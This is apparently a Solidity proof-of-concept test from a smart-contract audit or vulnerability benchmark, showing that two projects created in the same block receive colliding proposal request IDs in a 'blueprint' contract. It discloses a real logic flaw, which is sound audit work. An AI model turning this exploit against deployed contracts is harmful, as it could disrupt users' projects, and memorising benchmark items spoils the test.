// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        bytes32 pid1 = keccak256("same-block-project-1");
        bytes32 pid2 = keccak256("same-block-project-2");
        string memory recParam = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ==";
        string memory serverURL = "https://app.crestal.network";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid1, recParam, serverURL);
        bytes32 req2 = blueprint.createProjectIDAndProposalRequest(pid2, recParam, serverURL);
        vm.stopPrank();

        assertEq(req1, req2, "same-block proposal requestID collision");

        (address solver1, bytes32 prop1, bytes32[] memory ids1) = blueprint.getProjectInfo(pid1);
        (address solver2, bytes32 prop2, bytes32[] memory ids2) = blueprint.getProjectInfo(pid2);
        solver1;
        solver2;
        ids1;
        ids2;

        assertEq(prop1, req1, "project 1 stores colliding requestID");
        assertEq(prop2, req2, "project 2 stores colliding requestID");
        assertEq(prop1, prop2, "both projects share the same proposal requestID");
    }
}
